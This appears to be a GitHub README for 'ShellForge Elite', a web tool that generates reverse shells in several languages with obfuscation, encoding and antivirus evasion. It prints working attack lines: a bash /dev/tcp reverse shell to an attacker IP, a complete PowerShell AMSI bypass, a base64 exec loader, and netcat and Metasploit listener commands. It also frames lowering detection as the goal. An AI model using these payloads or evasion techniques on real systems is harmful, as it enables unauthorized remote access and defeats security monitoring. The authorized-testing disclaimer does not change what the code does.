# ShellForge Elite

Advanced Reverse Shell Generator with AV Evasion & Obfuscation

```
 ███████╗██╗  ██╗███████╗██╗     ██╗     ███████╗ ██████╗ ██████╗  ██████╗ ███████╗
 ██╔════╝██║  ██║██╔════╝██║     ██║     ██╔════╝██╔═══██╗██╔══██╗██╔════╝ ██╔════╝
 ███████╗███████║█████╗  ██║     ██║     █████╗  ██║   ██║██████╔╝██║  ███╗█████╗  
 ╚════██║██╔══██║██╔══╝  ██║     ██║     ██╔══╝  ██║   ██║██╔══██╗██║   ██║██╔══╝  
 ███████║██║  ██║███████╗███████╗███████╗██║     ╚██████╔╝██║  ██║╚██████╔╝███████╗
 ╚══════╝╚═╝  ╚═╝╚══════╝╚══════╝╚══════╝╚═╝      ╚═════╝ ╚═╝  ╚═╝ ╚═════╝ ╚══════╝
                                ELITE EDITION
```

## ⚠️ DISCLAIMER

**FOR AUTHORIZED PENETRATION TESTING ONLY**

This tool is designed for security professionals and ethical hackers. Only use on systems you own or have explicit written permission to test. Unauthorized access to computer systems is illegal.

## Features

💀 **Advanced Shell Generation**
- Bash, Python, PHP, PowerShell, Perl, Ruby, Netcat, Java, Node.js
- Custom LHOST/LPORT configuration
- One-click copy to clipboard

🔒 **Obfuscation Engine**
- Variable name randomization
- String encoding
- Command substitution
- Language-specific obfuscation

🛡️ **AV Evasion**
- AMSI Bypass (PowerShell)
- Sleep/delay injection
- Anti-sandbox techniques
- Polymorphic payload generation

🔐 **Encoding Options**
- Base64
- URL Encoding
- Hex
- Double Base64

📊 **Detection Score**
- Real-time detection probability
- Keyword analysis
- Payload complexity scoring

🎨 **Hacker UI**
- Matrix-style interface
- Terminal aesthetic
- Real-time payload preview
- Listener setup commands

## Installation

```bash
git clone https://github.com/justmclovin/shellforge.git
cd shellforge
pip install -r requirements.txt
python app.py
```

Open browser: `http://localhost:5000`

## Usage

### Basic Shell Generation

1. Select shell type (Bash, Python, etc.)
2. Enter your attacker IP (LHOST)
3. Enter listener port (LPORT)
4. Click "GENERATE PAYLOAD"
5. Copy payload and listener command

### Advanced Features

**Obfuscation:**
- Enable to randomize variable names
- Encodes commands
- Harder to detect in logs

**AV Evasion:**
- PowerShell: AMSI bypass
- Python/Bash: Timing delays
- Anti-sandbox checks

**Encoding:**
- Base64: Standard encoding
- Hex: Hexadecimal representation
- URL: URL-safe encoding
- Double Base64: Extra layer

### Examples

**Basic Bash Shell:**
```bash
bash -i >& /dev/tcp/10.10.10.10/4444 0>&1
```

**Obfuscated Python:**
```python
import base64;exec(base64.b64decode('aW1wb3J0IHNvY2tldC4uLg=='))
```

**PowerShell with AMSI Bypass:**
```powershell
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')...
```

## Detection Score Explained

- **0-30%:** High detection risk (basic payload)
- **31-70%:** Medium detection risk (some evasion)
- **71-100%:** Low detection risk (obfuscated + encoded)

## Supported Shells

| Language | Obfuscation | AV Evasion | Notes |
|----------|-------------|------------|-------|
| Bash | ✅ | ✅ | Variable substitution |
| Python | ✅ | ✅ | Base64 + delays |
| PHP | ✅ | ❌ | Base64 encoding |
| PowerShell | ✅ | ✅ | AMSI bypass |
| Perl | ✅ | ❌ | Socket obfuscation |
| Ruby | ❌ | ❌ | Standard shell |
| Netcat | ❌ | ❌ | Standard nc |
| Java | ❌ | ❌ | Runtime exec |
| Node.js | ❌ | ❌ | Require obfuscation |

## Listener Setup

The tool automatically generates listener commands:

```bash
# Netcat
nc -lvnp 4444

# Metasploit (future feature)
msfconsole -q -x "use exploit/multi/handler; set payload python/meterpreter/reverse_tcp; set LHOST 10.10.10.10; set LPORT 4444; exploit"
```

## Project Structure

```
shellforge/
├── app.py                  # Main Flask app
├── core/
│   ├── shell_generator.py # Shell templates
│   ├── obfuscator.py      # Obfuscation engine
│   └── encoder.py         # Encoding functions
├── app/
│   ├── static/
│   │   ├── css/
│   │   │   └── style.css  # Hacker UI
│   │   └── js/
│   │       └── app.js     # Frontend logic
│   └── templates/
│       └── index.html     # Web interface
└── requirements.txt
```

## Roadmap

- [ ] Meterpreter payload generation
- [ ] Custom payload templates
- [ ] Payload history
- [ ] QR code generation for mobile
- [ ] Multi-stage payloads
- [ ] Encrypted reverse shells
- [ ] Docker support
- [ ] REST API

## Technical Details

### Obfuscation Techniques

**Bash:**
- Variable substitution: `${PATH%%:*}`
- IFS manipulation: `${IFS}`
- Command obfuscation

**Python:**
- Base64 encoding
- Dynamic imports
- String concatenation

**PowerShell:**
- Base64 EncodedCommand
- String array joins
- AMSI patching

### AV Evasion Methods

**AMSI Bypass (PowerShell):**
```powershell
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

**Sleep Injection:**
```python
import time; time.sleep(2)
```

**Variable Randomization:**
- 8-character random var names
- Different each generation

## Legal & Ethics

This tool is for:
- ✅ Authorized penetration testing
- ✅ CTF competitions
- ✅ Personal lab environments
- ✅ Security research
- ✅ Educational purposes

This tool is NOT for:
- ❌ Unauthorized system access
- ❌ Malicious activities
- ❌ Illegal hacking
- ❌ Any unethical use

**YOU are responsible for how you use this tool.**

## Contributing

Contributions welcome! Areas:
- More shell types (Go, Rust, etc.)
- Better obfuscation algorithms
- New encoding methods
- UI improvements
- Payload templates

## License

MIT License - Use responsibly

## Credits

- Inspired by: PentestMonkey, PayloadsAllTheThings
- Shell payloads: Various security researchers
- UI Design: Cyberpunk/Matrix aesthetic

---

**Made with 💀 by justmclovin**

*Stay legal. Stay ethical. Happy hacking!*
